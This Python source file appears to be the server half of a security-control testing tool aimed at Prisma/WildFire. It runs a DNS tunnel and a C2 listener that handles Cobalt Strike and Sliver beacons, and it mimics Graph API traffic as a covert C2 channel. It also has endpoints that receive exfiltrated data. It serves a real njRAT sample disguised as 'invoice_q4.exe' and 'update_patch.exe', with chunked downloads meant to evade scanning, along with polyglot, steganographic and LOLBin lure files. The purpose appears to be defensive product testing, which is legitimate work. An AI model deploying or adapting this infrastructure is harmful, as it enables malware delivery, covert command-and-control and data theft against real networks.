"""
PAPT Server — papt.shop
========================
Runs on the AWS server. Serves as:
  - Real DNS tunnel server (port 53) for *.tunnel.papt.shop
  - Real C2 HTTP listener (port 80) with CS/Sliver profiles
  - WildFire test file server (fresh files each request)
  - Status API (port 8080) so the client can verify attacks arrived

Deploy: docker compose up -d
"""

import asyncio
import logging
import os
import time
from pathlib import Path

import uvicorn
from fastapi import FastAPI, Request, Response
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import JSONResponse, HTMLResponse, StreamingResponse

from dns_server import start_dns_server, get_events as dns_events
from c2_profiles import (
    parse_cs_beacon, make_cs_response,
    parse_sliver_beacon, make_sliver_response,
    record_checkin, get_checkins,
)
from file_gen import generate_pe_test, generate_pdf_test, generate_office_test, generate_polyglot_pdf, generate_stego_png, generate_cer_lolbin

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(name)s] %(levelname)s: %(message)s",
)
log = logging.getLogger("papt.server")

SERVER_IP = os.getenv("SERVER_IP", "")
DOMAIN = os.getenv("DOMAIN", "papt.shop")

# ---------------------------------------------------------------------------
# Main C2 / file server on port 80
# ---------------------------------------------------------------------------

c2_app = FastAPI(title="PAPT C2 Server", docs_url=None, redoc_url=None)
c2_app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])


@c2_app.middleware("http")
async def c2_dispatcher(request: Request, call_next):
    """
    Main C2 dispatcher — detects and handles CS/Sliver beacons,
    then falls through to the normal file server for everything else.
    """
    path = request.url.path
    headers = dict(request.headers)
    body = await request.body()

    # Record session ID for ANY request that carries X-Papt-Session
    # (covers Log4Shell, certutil, Graph API mimic, HTTP Smuggling, etc.)
    generic_session = request.headers.get("x-papt-session", "")
    if generic_session and not any(tag in generic_session for tag in ("cs-", "sliver-")):
        record_checkin(generic_session, "generic_hit", {
            "path": path,
            "method": request.method,
            "user_agent": headers.get("user-agent", ""),
            "source_ip": request.client.host if request.client else "unknown",
        })

    # Detect Cobalt Strike beacon
    cs = parse_cs_beacon(headers, path, body)
    if cs:
        # Prefer the PAPT session header — it matches what _check_arrival queries for
        session_id = request.headers.get("x-papt-session", cs["session_id"])[:20]
        record_checkin(session_id, "cobalt_strike", {**cs, "session_id": session_id})
        resp = make_cs_response(session_id)
        return Response(
            content=resp["body"],
            status_code=resp["status_code"],
            headers=resp["headers"],
        )

    # Detect Sliver beacon
    sliver = parse_sliver_beacon(headers, path, body)
    if sliver:
        # Use PAPT session header as primary key
        session_id = request.headers.get("x-papt-session",
                       headers.get("x-session-id", "sliver-" + str(int(time.time()))))[:20]
        record_checkin(session_id, "sliver", {**sliver, "session_id": session_id})
        resp = make_sliver_response(session_id)
        return Response(
            content=resp["body"],
            status_code=resp["status_code"],
            headers=resp["headers"],
        )

    return await call_next(request)


# WildFire test file endpoints — fresh files every request (never-before-seen hashes)
@c2_app.get("/files/test.exe")
async def serve_pe():
    data, filename = generate_pe_test()
    return Response(
        content=data,
        media_type="application/octet-stream",
        headers={
            "Content-Disposition": f"attachment; filename={filename}",
            "Server": "Apache/2.4.41",
            "X-PAPT-File": "pe-test",
        },
    )


@c2_app.get("/files/invoice.pdf")
async def serve_pdf():
    data, filename = generate_pdf_test()
    return Response(
        content=data,
        media_type="application/pdf",
        headers={
            "Content-Disposition": f"attachment; filename={filename}",
            "X-PAPT-File": "pdf-test",
        },
    )


@c2_app.get("/files/document.xlsm")
async def serve_office():
    data, filename = generate_office_test()
    return Response(
        content=data,
        media_type="application/vnd.ms-excel.sheet.macroEnabled.12",
        headers={
            "Content-Disposition": f"attachment; filename={filename}",
            "X-PAPT-File": "office-macro-test",
        },
    )


# DLP / data exfiltration capture endpoint
@c2_app.post("/api/exfil")
@c2_app.post("/api/data")
@c2_app.post("/collect")
async def capture_exfil(request: Request):
    body = await request.body()
    ct = request.headers.get("content-type", "")
    record_checkin("dlp", "data_exfil", {
        "content_type": ct,
        "body_size": len(body),
        "body_preview": body[:200].decode("utf-8", errors="replace"),
        "source_ip": request.client.host if request.client else "unknown",
    })
    return JSONResponse({"status": "ok", "received": len(body)})


# SQL/Command injection capture
@c2_app.get("/vuln")
@c2_app.post("/vuln")
async def capture_injection(request: Request):
    params = dict(request.query_params)
    body = (await request.body()).decode("utf-8", errors="replace")[:500]
    session_id = request.headers.get("x-papt-session", str(int(time.time())))[:20]
    record_checkin(session_id, "injection", {
        "params": str(params)[:300],
        "body": body,
        "path": request.url.path,
        "source_ip": request.client.host if request.client else "unknown",
    })
    return Response(content="<html><body>Query result: (1 row)</body></html>", media_type="text/html")


@c2_app.get("/files/invoice-polyglot.pdf")
async def serve_polyglot():
    data, filename = generate_polyglot_pdf()
    return Response(
        content=data,
        media_type="application/pdf",
        headers={
            "Content-Disposition": f"attachment; filename={filename}",
            "X-PAPT-File": "polyglot-pdf-pe",
        },
    )


@c2_app.get("/images/stego.png")
@c2_app.get("/images/banner.png")
async def serve_stego_png(request: Request):
    session_id = request.headers.get("x-stego-session", request.headers.get("x-papt-session", ""))
    data = generate_stego_png(session_id)
    return Response(
        content=data,
        media_type="image/png",
        headers={
            "Cache-Control": "public, max-age=3600",
            "X-Content-Type-Options": "nosniff",
        },
    )


@c2_app.get("/pki/rootca.cer")
@c2_app.get("/files/rootca.cer")
async def serve_cer_lolbin():
    data, filename = generate_cer_lolbin()
    return Response(
        content=data,
        media_type="application/pkix-cert",
        headers={
            "Content-Disposition": f"attachment; filename={filename}",
            "X-PAPT-File": "cer-lolbin",
        },
    )


@c2_app.get("/graph/v1.0/users/me/messages")
@c2_app.get("/graph/v1.0/me/messages")
async def serve_graph_c2(request: Request):
    """Cobalt Strike Graph API mimic — returns a fake Graph API JSON response as CS beacon response."""
    session_id = request.headers.get("x-papt-session", "graph-" + str(int(time.time())))[:20]
    record_checkin(session_id, "cs_graph_mimic", {
        "path": request.url.path,
        "auth": request.headers.get("authorization", "")[:40],
        "user_agent": request.headers.get("user-agent", ""),
        "source_ip": request.client.host if request.client else "unknown",
    })
    # Return fake Graph API JSON — the CS beacon is encoded in @odata.nextLink
    beacon_encoded = "PAPT_C2_" + session_id
    import base64 as _b64
    return JSONResponse({
        "@odata.context": "https://graph.microsoft.com/v1.0/$metadata#users('me')/messages",
        "@odata.nextLink": f"https://graph.microsoft.com/v1.0/users/me/messages?$skiptoken={_b64.b64encode(beacon_encoded.encode()).decode()}",
        "value": [
            {
                "id": "PAPT_MSG_01",
                "subject": "Re: Q4 Budget Review",
                "isRead": False,
                "receivedDateTime": "2026-12-13T10:00:00Z",
                "bodyPreview": "Please review the attached document...",
            }
        ]
    })


@c2_app.get("/samples/bladabindi.exe")
async def serve_bladabindi(request: Request):
    """Real modified Bladabindi (njRAT) sample — served for WildFire sandbox testing.
    Accessed via EC2 hostname (not papt.shop) so domain reputation doesn't block it
    and WildFire actually gets to scan the file content."""
    from pathlib import Path as _Path
    p = _Path("/app/samples/bladabindi.exe")
    if not p.exists():
        return JSONResponse({"error": "sample not ready — rebuild Docker image"}, status_code=404)
    data = p.read_bytes()
    return Response(
        content=data,
        media_type="application/octet-stream",
        headers={
            "Content-Disposition": "attachment; filename=invoice_q4.exe",
            "Accept-Ranges": "bytes",
            "Content-Length": str(len(data)),
            "Server": "Apache/2.4.54",
            "X-PAPT-File": "real-malware-modified",
        },
    )


@c2_app.get("/samples/malware-chunk.exe")
async def serve_malware_range(request: Request):
    """Same Bladabindi sample but with HTTP Range support for the chunked-download bypass test.
    Downloads first N bytes only — tests whether WildFire inspects partial downloads."""
    from pathlib import Path as _Path
    p = _Path("/app/samples/bladabindi.exe")
    if not p.exists():
        return JSONResponse({"error": "sample not ready — rebuild Docker image"}, status_code=404)
    data = p.read_bytes()
    total = len(data)

    range_hdr = request.headers.get("range", "")
    if range_hdr.startswith("bytes="):
        try:
            rng = range_hdr[6:].split("-")
            start = int(rng[0]) if rng[0] else 0
            end   = int(rng[1]) if len(rng) > 1 and rng[1] else total - 1
            end   = min(end, total - 1)
            chunk = data[start:end + 1]
            return Response(
                content=chunk,
                status_code=206,
                media_type="application/octet-stream",
                headers={
                    "Content-Range":  f"bytes {start}-{end}/{total}",
                    "Accept-Ranges":  "bytes",
                    "Content-Length": str(len(chunk)),
                    "Server":         "Apache/2.4.54",
                },
            )
        except (ValueError, IndexError):
            pass

    # No Range header — serve full file
    return Response(
        content=data,
        media_type="application/octet-stream",
        headers={
            "Content-Disposition": "attachment; filename=update_patch.exe",
            "Accept-Ranges":       "bytes",
            "Content-Length":      str(total),
            "Server":              "Apache/2.4.54",
        },
    )


# Health check
@c2_app.get("/health")
async def health():
    return {"status": "papt-server", "domain": DOMAIN, "ip": SERVER_IP}


# ---------------------------------------------------------------------------
# Status / admin API on port 8080
# ---------------------------------------------------------------------------

admin_app = FastAPI(title="PAPT Status API", docs_url=None, redoc_url=None)
admin_app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])


@admin_app.get("/api/status")
async def status():
    """Overall server status."""
    all_checkins = get_checkins()
    all_dns = dns_events()
    return {
        "domain": DOMAIN,
        "server_ip": SERVER_IP,
        "total_c2_checkins": len(all_checkins),
        "total_dns_events": len(all_dns),
        "last_c2": all_checkins[-1] if all_checkins else None,
        "last_dns": all_dns[-1] if all_dns else None,
    }


@admin_app.get("/api/events/c2")
async def c2_events(session_id: str = "", since: float = 0.0):
    """Get C2 checkin events (optionally filtered by session and time)."""
    events = get_checkins(session_id or None, since)
    return {"events": events, "count": len(events)}


@admin_app.get("/api/events/dns")
async def dns_event_log(session_id: str = "", since: float = 0.0):
    """Get DNS tunnel events."""
    events = dns_events(session_id or None, since)
    return {"events": events, "count": len(events)}


@admin_app.get("/api/check/{session_id}")
async def check_session(session_id: str, since: float = 0.0):
    """
    Check if a specific test session's attack traffic reached the server.
    Used by the PAPT client to determine BLOCKED vs NOT_BLOCKED.

    Returns:
      arrived: true  → traffic NOT BLOCKED by Prisma (attack succeeded)
      arrived: false → Prisma blocked the traffic before it reached us (BLOCKED)
    """
    c2 = get_checkins(session_id, since)
    dns = dns_events(session_id, since)
    arrived = len(c2) > 0 or len(dns) > 0
    return {
        "session_id": session_id,
        "arrived": arrived,
        "c2_events": len(c2),
        "dns_events": len(dns),
        "verdict": "NOT_BLOCKED — attack traffic reached PAPT server" if arrived
                   else "BLOCKED — no traffic received (Prisma stopped it)",
        "events": c2 + dns,
    }


# ---------------------------------------------------------------------------
# Startup — launch both apps and DNS server
# ---------------------------------------------------------------------------

async def run_all():
    # Start DNS tunnel server in background
    asyncio.create_task(start_dns_server(host="0.0.0.0", port=53, server_ip=SERVER_IP))

    # C2 server on port 8081 (non-standard — Prisma must detect behavior not port)
    config_c2 = uvicorn.Config(c2_app, host="0.0.0.0", port=8081, log_level="info")
    server_c2 = uvicorn.Server(config_c2)

    # Admin API on port 9090 (8080 may be taken by other services)
    config_admin = uvicorn.Config(admin_app, host="0.0.0.0", port=9090, log_level="info")
    server_admin = uvicorn.Server(config_admin)

    log.info("=" * 60)
    log.info("PAPT Server starting")
    log.info("  C2 HTTP   : http://0.0.0.0:8081")
    log.info("  Admin API : http://0.0.0.0:9090")
    log.info("  DNS tunnel: udp/tcp 0.0.0.0:53  (tunnel.papt.shop)")
    log.info("  Server IP : %s", SERVER_IP or "auto-detect")
    log.info("=" * 60)
    await asyncio.gather(server_c2.serve(), server_admin.serve())


if __name__ == "__main__":
    asyncio.run(run_all())
